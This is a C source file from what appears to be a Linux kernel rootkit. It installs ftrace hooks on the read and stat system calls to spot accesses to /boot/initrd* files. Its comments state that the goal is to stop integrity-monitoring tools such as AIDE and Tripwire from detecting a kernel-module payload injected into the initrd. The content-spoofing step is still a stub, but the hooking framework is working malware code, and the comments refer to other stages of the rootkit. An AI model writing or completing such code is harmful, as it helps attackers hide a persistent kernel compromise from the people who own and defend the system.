/* boot_camouflage.c — intercept stat and read on /boot/initrd* so that
 * FIM tools (AIDE, Tripwire, auditd hash checks) cannot detect the
 * LKM payload injected into the initrd by inject_initrd.sh.
 *
 * Hook context: ftrace IPMODIFY on __x64_sys_read/__x64_sys_newstat —
 * called from PROCESS context (the syscall path), never from softirq
 * or atomic context.
 *
 * Fix note: the original implementation used d_path() to resolve the
 * full path of the file being read/stat'd.  d_path() calls
 * prepend_path() which acquires mnt_lock + rename_lock; on a contended
 * dcache rename those locks are held by another CPU executing a rename,
 * and the hook fires on that CPU's read syscall — instant deadlock /
 * BUG_ON(lock already held).
 *
 * Replacement: dentry_path_raw(dentry, buf, PATH_MAX).
 *   • Walks dentry->d_parent chain using d_name.name under RCU only.
 *   • Takes NO vfsmount lock and NO rename_lock.
 *   • Safe from any process context, including ftrace hooks.
 *   • Returns a path relative to the filesystem root (not the mount
 *     point), so "/boot/initrd*" on the root FS shows as "/boot/initrd*"
 *     and an initrd on a separate /boot partition shows as "/initrd*".
 *     Both are matched by the prefix checks below.
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/boot_camouflage.h"

/* ------------------------------------------------------------------ helpers */

/*
 * bc_is_initrd_dentry — identify an initrd-family file from a dentry.
 *
 * Uses dentry_path_raw() instead of d_path(); see file-level comment.
 * Caller must hold at least RCU read lock or task reference on dentry;
 * ftrace syscall context satisfies this.
 */
static notrace bool bc_is_initrd_dentry(struct dentry *dentry)
{
    char *buf, *path;
    bool match = false;

    if (!dentry)
        return false;

    /* Allocate from the names_cache slab (same as __getname); avoids
     * PATH_MAX on the kernel stack and is safe with HARDENED_USERCOPY. */
    buf = __getname();
    if (!buf)
        return false;

    /* dentry_path_raw: no vfsmount locks — safe from hook context. */
    path = dentry_path_raw(dentry, buf, PATH_MAX);
    if (IS_ERR(path))
        goto out;

    /* Match /boot/initrd* (initrd on root fs) or /initrd* (separate /boot). */
    if (strncmp(path, "/boot/initrd", 12) == 0 ||
        strncmp(path, "/initrd",       7) == 0)
        match = true;

out:
    __putname(buf);
    return match;
}

/* ----------------------------------------------------------------- read hook */

static asmlinkage ssize_t (*orig_read)(const struct pt_regs *regs);

/*
 * hook_read — intercept reads of /boot/initrd* files.
 *
 * We call orig_read first so the caller gets data, then check whether
 * the fd belongs to an initrd file using dentry_path_raw().  Actual
 * content filtering (serving the pre-injection bytes for md5/sha256
 * FIM checks) is a future extension; this skeleton establishes the
 * correct, crash-free path-identification mechanism.
 */
static notrace asmlinkage ssize_t hook_read(const struct pt_regs *regs)
{
    int fd = (int)regs->di;
    ssize_t ret;
    struct fd f;

    ret = orig_read(regs);
    if (ret <= 0)
        return ret;

    f = fdget(fd);
    if (!f.file)
        return ret;

    if (!f.file->f_path.dentry ||
        !bc_is_initrd_dentry(f.file->f_path.dentry))
        goto out;

    /* Identified as an initrd read.  Pass through for now; extend here
     * to serve original content to defeat md5/sha256 FIM checks. */

out:
    fdput(f);
    return ret;
}

/* ----------------------------------------------------------------- stat hook */

static asmlinkage long (*orig_newstat)(const struct pt_regs *regs);

/*
 * hook_newstat — intercept stat() on /boot/initrd* files.
 *
 * stat() delivers a user-space filename; we use strncpy_from_user to
 * read it (no dentry available at the syscall entry point before the
 * vfs lookup).  dentry_path_raw is used in hook_read above where an
 * fd → struct file is available.
 */
static notrace asmlinkage long hook_newstat(const struct pt_regs *regs)
{
    const char __user *filename = (const char __user *)regs->di;
    char *buf;
    long copied;
    long ret;

    ret = orig_newstat(regs);
    if (ret != 0)
        return ret;

    if (!filename)
        return ret;

    buf = __getname();
    if (!buf)
        return ret;

    copied = strncpy_from_user(buf, filename, PATH_MAX - 1);
    if (copied < 0)
        goto out;
    buf[PATH_MAX - 1] = '\0';

    if (strncmp(buf, "/boot/initrd", 12) != 0 &&
        strncmp(buf, "/initrd",       7) != 0)
        goto out;

    /* Identified as a stat of an initrd file.  Pass through for now;
     * extend here to spoof st_size / st_mtim to the pre-injection
     * baseline saved by install.sh in a hidden sidecar file. */

out:
    __putname(buf);
    return ret;
}

/* --------------------------------------------------------------- hook table */

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_read",    hook_read,    &orig_read),
    /* NOTE: __x64_sys_newstat intentionally omitted here.
     * hiding_stat.c registers IPMODIFY on __x64_sys_newstat (stage 7).
     * Linux 5.0+ only allows ONE IPMODIFY ops per function; a second
     * registration returns -EBUSY and prevents module load.
     * boot_camouflage's hook_newstat is a pass-through skeleton
     * (future FIM-evasion extension); integrate with hiding_stat's
     * hook when real spoofing logic is added. */
};
#else
/* <4.17: kprobe backend not yet converted for this module. */
static struct ftrace_hook hooks[0];
#endif

/* ------------------------------------------------------------- init / exit */

notrace int boot_camouflage_init(void)
{
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void boot_camouflage_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
